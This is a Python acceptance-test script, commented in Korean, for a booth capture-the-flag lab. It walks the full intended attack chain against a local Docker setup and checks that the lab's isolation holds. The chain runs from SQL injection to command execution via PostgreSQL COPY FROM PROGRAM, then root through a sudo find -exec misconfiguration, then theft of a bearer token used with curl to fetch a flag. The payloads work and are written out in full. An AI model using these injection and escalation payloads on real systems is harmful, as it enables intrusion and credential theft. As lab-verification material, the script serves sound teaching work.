#!/usr/bin/env python3
"""부스 랩 합격 테스트. 행사 전에 한 번 돌리세요.

4단계가 실제로 뚫리는지, 그리고 뚫려서는 안 되는 것이 막혀 있는지를 같이 봅니다.
참가자와 똑같이 검색 API 하나만 써서 flag 까지 갑니다.

  py -I verify.py

모든 줄이 PASS 여야 합니다. 하나라도 FAIL 이면 그 항목을 고치기 전에 행사에 쓰지 마세요.

주의 하나. COPY ... FROM PROGRAM 'cmd' 의 cmd 는 SQL 문자열 리터럴입니다. 명령 안에
작은따옴표를 쓰려면 SQL 규칙대로 두 개로 겹쳐 써야 합니다. 안 그러면 문자열이 중간에
끊겨 SQL 문법 오류가 나고, 출력이 비어서 "막혀 있다"로 오독됩니다. 참가자도 4단계에서
같은 벽을 만나므로 힌트에 넣어 두세요.
"""

import json
import re
import subprocess
import sys
import urllib.parse
import urllib.request
from pathlib import Path

API = "http://127.0.0.1:8099/api/v1/timing/search"
HERE = Path(__file__).resolve().parent

results = []


def check(name, ok, detail=""):
    results.append((name, bool(ok), detail))
    print("%-4s %-42s %s" % ("PASS" if ok else "FAIL", name, str(detail)[:140]))
    return bool(ok)


def search(q, timeout=40):
    url = API + "?q=" + urllib.parse.quote(q, safe="")
    with urllib.request.urlopen(url, timeout=timeout) as r:
        return json.loads(r.read().decode("utf-8"))


def col(res, idx=1):
    out = []
    for row in res.get("rows") or []:
        if len(row) > idx and row[idx] is not None:
            out.append(str(row[idx]))
    return out


def copy_program(cmd, tag):
    """참가자가 쓰는 2단계 구문. 명령 하나를 DB 서버에서 실행하고 결과를 받습니다."""
    sql_cmd = cmd.replace("'", "''")  # SQL 리터럴 안의 작은따옴표는 겹쳐 쓴다
    q = ("'; CREATE TEMP TABLE %s(t text); COPY %s FROM PROGRAM '%s'; "
         "SELECT NULL, t, NULL, NULL FROM %s; --" % (tag, tag, sql_cmd, tag))
    res = search(q)
    res["_out"] = "\n".join(col(res, 1))
    res["_err"] = res.get("db_error") or ""
    return res


def http_code(target, header=None, tag="h"):
    """db 컨테이너에서 대상에 HTTP 로 닿는지 봅니다. 닿지 못하면 빈 문자열입니다."""
    cmd = "curl -s -m 5 -o /dev/null -w %{http_code}"
    if header:
        cmd += " -H '" + header + "'"
    cmd += " " + target
    r = copy_program(cmd, tag)
    return r["_out"].strip(), r["_err"]


def dexec(*args, timeout=60):
    return subprocess.run(
        ["docker", "exec", *args], capture_output=True, text=True,
        encoding="utf-8", errors="replace", timeout=timeout,
    )


print("=== 대조군: 정상 경로가 살아 있는가 ===")
r = search("노르드")
check("정상 검색이 동작한다", r.get("ok") and len(r.get("rows") or []) == 1,
      "rows=%d" % len(r.get("rows") or []))

r = search("zzzz없는드라이버zzzz")
check("없는 이름은 0행 (음성 대조)", r.get("ok") and len(r.get("rows") or []) == 0,
      "rows=%d" % len(r.get("rows") or []))

print()
print("=== 1단계 SQL 인젝션 ===")
r = search("'")
err = r.get("db_error") or ""
check("따옴표 하나로 DB 에러가 드러난다", "unterminated quoted string" in err, err[:100])

r = search("' OR 1=1 --")
hidden = [x for x in col(r, 1) if "레이스 컨트롤" in x]
notes = " | ".join(col(r, 3))
check("숨은 운영 메모가 보인다", len(hidden) >= 2, "hidden_rows=%d" % len(hidden))
check("메모가 슈퍼유저 단서를 준다", "postgres" in notes, "postgres 언급 %s" % ("있음" if "postgres" in notes else "없음"))
check("메모가 S2 실행 단서를 준다",
      all(x in notes for x in ("COPY FROM PROGRAM", "maint_out", "SELECT")),
      "COPY/maint_out/SELECT 단서 %s" %
      ("있음" if all(x in notes for x in ("COPY FROM PROGRAM", "maint_out", "SELECT")) else "없음"))

r = search("' UNION SELECT NULL, current_user, current_setting('is_superuser'), NULL --")
vals = col(r, 1) + col(r, 2)
check("접속 계정이 postgres 슈퍼유저다", "postgres" in vals and "on" in vals,
      ",".join(v for v in vals if v in ("postgres", "on")))

print()
print("=== 2단계 DB 에서 명령 실행 ===")
r = copy_program("id", "o1")
check("COPY FROM PROGRAM 으로 명령이 돈다", "uid=" in r["_out"], r["_out"][:100])
check("그 명령은 postgres 사용자로 돈다", "(postgres)" in r["_out"], r["_out"][:100])

r = copy_program("cat /var/lib/postgresql/MAINTENANCE.txt", "o2")
check("3단계로 가는 운영 메모를 읽는다", "sudo -l" in r["_out"], "sudo -l 언급 %s" % ("있음" if "sudo -l" in r["_out"] else "없음"))

print()
print("=== 3단계 sudo 설정 실수로 root ===")
r = copy_program("sudo -l", "o3")
check("sudo -l 이 find 예외를 보여 준다",
      "/usr/bin/find" in r["_out"] and "NOPASSWD" in r["_out"], "find 예외 노출")

r = copy_program(r"sudo find . -exec id \; -quit", "o4")
check("find 의 -exec 로 root 가 된다", "uid=0(root)" in r["_out"], r["_out"][:100])
check("-quit 가 출력을 한 줄로 끊는다", len(col(r, 1)) == 1, "lines=%d" % len(col(r, 1)))

print()
print("=== 4단계 토큰 탈취와 사내 서버 ===")
r = copy_program("sudo find /root -type f", "o5")
files = col(r, 1)
check("root 전용 파일을 찾아낸다", any("design.env" in f for f in files), ",".join(files)[:100])

r = copy_program(r"sudo find /root/backup/design.env -exec cat {} \;", "o6")
m = re.search(r"DESIGN_TOKEN=(\S+)", r["_out"])
u = re.search(r"DESIGN_URL=(\S+)", r["_out"])
check("토큰과 주소를 꺼낸다", bool(m and u), (m.group(1)[:14] + "..." if m else "추출 실패"))

token = m.group(1) if m else ""
url = u.group(1) if u else ""
flag = ""
if token and url:
    r = copy_program("curl -s -H 'Authorization: Bearer " + token + "' " + url, "o7")
    fm = re.search(r"(TEAM_N1TRO\{[^}]+\})", r["_out"])
    flag = fm.group(1) if fm else ""
    check("설계도와 flag 를 받아 온다", bool(flag), flag or (r["_out"] or r["_err"])[:100])
    check("설계도 본문도 함께 온다", "2027" in r["_out"], "blueprint %s" % ("있음" if "2027" in r["_out"] else "없음"))
else:
    check("설계도와 flag 를 받아 온다", False, "토큰 추출 실패로 진행 불가")

env_file = HERE / ".env"
if env_file.exists() and flag:
    want = ""
    for line in env_file.read_text(encoding="utf-8").splitlines():
        if line.startswith("FLAG="):
            want = line[5:].strip()
    check("flag 가 .env 의 값과 일치한다", flag == want, "%s" % flag)

if token:
    check("설계 서버 토큰은 매 판 새로 돈다 (접두사 확인)", token.startswith("dsn_") and len(token) > 24,
          "%s... (%d자)" % (token[:12], len(token)))

print()
print("=== 막혀 있어야 하는 것 ===")
r = copy_program("cat /root/backup/design.env", "n1")
leaked = ("DESIGN_TOKEN" in r["_out"]) or (token and token in r["_out"])
check("3단계 없이 평문 cat 은 거부된다", not leaked,
      "명령 실패로 거부됨" if r["_err"] else (r["_out"][:80] or "빈 출력"))

if url:
    code, _ = http_code(url, None, "n2")
    check("토큰 없이 설계 서버는 401", code == "401", "http=%r" % code)

    code, _ = http_code(url, "Authorization: Bearer dsn_wrongtoken", "n3")
    check("틀린 토큰은 403", code == "403", "http=%r" % code)

r = copy_program("env", "n4")
check("토큰이 프로세스 환경에 남지 않았다",
      "DESIGN_TOKEN" not in r["_out"] and "LAB_DESIGN" not in r["_out"],
      "환경변수 %d개 중 토큰 없음" % len(col(r, 1)))

r = copy_program("cat /proc/1/environ", "n5")
check("PID 1 환경에도 토큰이 없다",
      "DESIGN_TOKEN" not in r["_out"] and "LAB_DESIGN" not in r["_out"], "")

print()
print("=== 컨테이너 격리 (여기가 뚫리면 부스 노트북이 열립니다) ===")

# 먼저 양성 대조. 이게 실패하면 아래 "못 닿는다" 결과는 전부 신뢰할 수 없습니다.
pc, pcerr = http_code("http://design:8000/", None, "x0")
ctrl_ok = check("양성 대조: 사내 서버에는 닿는다 (200)", pc == "200", "http=%r %s" % (pc, pcerr[:60]))

for target, label, tag in (
    ("http://1.1.1.1", "인터넷", "x1"),
    ("http://8.8.8.8", "외부 DNS", "x2"),
    ("http://host.docker.internal:8099", "노트북 호스트", "x3"),
    ("http://172.17.0.1:8099", "도커 기본 게이트웨이", "x4"),
    ("http://192.168.1.50:8099", "노트북 LAN IP", "x5"),
    ("http://192.168.1.1", "LAN 라우터", "x6"),
):
    code, _ = http_code(target, None, tag)
    ok = code in ("", "000")
    check("db 에서 %s 에 못 닿는다" % label, ok and ctrl_ok, "http=%r%s" % (code, "" if ctrl_ok else " (양성대조 실패)"))

ins = dexec("n1tro-db", "sh", "-c",
            "ls /var/run/docker.sock 2>&1; echo ---; ls /mnt 2>&1; echo ---; grep -i ^CapEff /proc/self/status")
blob = ins.stdout or ""
check("docker.sock 이 마운트되지 않았다", "No such file" in blob,
      (blob.splitlines() or [""])[0][:100])
check("노트북 폴더가 마운트되지 않았다", "/mnt/c" not in blob and " c\n" not in blob, "")
capeff = [l for l in blob.splitlines() if l.lower().startswith("capeff")]
cap = capeff[0].split()[-1] if capeff else ""
check("권한 집합이 비워져 있다", bool(cap) and cap != "0000003fffffffff", capeff[0] if capeff else "읽기 실패")

print()
bad = [n for n, ok, _ in results if not ok]
print("합계 %d개 중 PASS %d, FAIL %d" % (len(results), len(results) - len(bad), len(bad)))
if bad:
    print("실패 항목:")
    for n in bad:
        print("  -", n)
print("RESULT:", "PASS" if not bad else "FAIL")
sys.exit(0 if not bad else 1)
